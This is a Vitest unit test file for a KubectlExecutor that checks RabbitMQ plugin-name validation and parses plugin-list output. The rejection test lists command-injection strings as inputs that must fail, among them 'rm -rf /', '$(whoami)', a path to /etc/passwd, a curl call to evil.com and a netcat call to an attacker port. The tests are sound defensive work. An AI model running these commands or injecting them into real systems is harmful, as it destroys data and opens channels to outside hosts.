import { describe, it, expect } from 'vitest';
import { KubectlExecutor } from '../kubectl-executor';

describe('KubectlExecutor', () => {
  const executor = new KubectlExecutor();

  describe('validatePluginName', () => {
    it('should accept valid plugin names', () => {
      expect(executor.validatePluginName('rabbitmq_management')).toBe(true);
      expect(executor.validatePluginName('rabbitmq_shovel')).toBe(true);
      expect(executor.validatePluginName('rabbitmq_prometheus')).toBe(true);
      expect(executor.validatePluginName('rabbitmq_amqp1_0')).toBe(true);
    });

    it('should reject invalid plugin names', () => {
      expect(executor.validatePluginName('')).toBe(false);
      expect(executor.validatePluginName('not_a_real_plugin')).toBe(false);
      expect(executor.validatePluginName('rabbitmq_management; rm -rf /')).toBe(false);
      expect(executor.validatePluginName('$(whoami)')).toBe(false);
      expect(executor.validatePluginName('`whoami`')).toBe(false);
      expect(executor.validatePluginName('../etc/passwd')).toBe(false);
      expect(executor.validatePluginName('rabbitmq_management && curl evil.com')).toBe(false);
      expect(executor.validatePluginName('rabbitmq_management | nc attacker 4444')).toBe(false);
    });
  });

  describe('parsePluginList', () => {
    it('should parse rabbitmq-plugins list output', () => {
      const output = `Listing plugins with pattern ".*" ...
 Configured: E = explicitly enabled; e = implicitly enabled
 | Status: * = running on rabbit@node1
 |/
[  ] rabbitmq_amqp1_0                  3.9.29
[E*] rabbitmq_management               3.9.29
[e*] rabbitmq_management_agent         3.9.29
[E*] rabbitmq_prometheus               3.9.29
[e*] rabbitmq_web_dispatch             3.9.29
`;
      // Access private method for testing
      const plugins = (executor as any).parsePluginList(output);
      expect(plugins).toHaveLength(5);

      const mgmt = plugins.find((p: any) => p.name === 'rabbitmq_management');
      expect(mgmt).toBeDefined();
      expect(mgmt.enabled).toBe(true);
      expect(mgmt.running).toBe(true);
      expect(mgmt.version).toBe('3.9.29');

      const amqp10 = plugins.find((p: any) => p.name === 'rabbitmq_amqp1_0');
      expect(amqp10).toBeDefined();
      expect(amqp10.enabled).toBe(false);
      expect(amqp10.running).toBe(false);

      const agent = plugins.find((p: any) => p.name === 'rabbitmq_management_agent');
      expect(agent).toBeDefined();
      expect(agent.enabled).toBe(true); // implicitly enabled
      expect(agent.running).toBe(true);
    });

    it('should handle empty output', () => {
      const plugins = (executor as any).parsePluginList('');
      expect(plugins).toHaveLength(0);
    });
  });
});
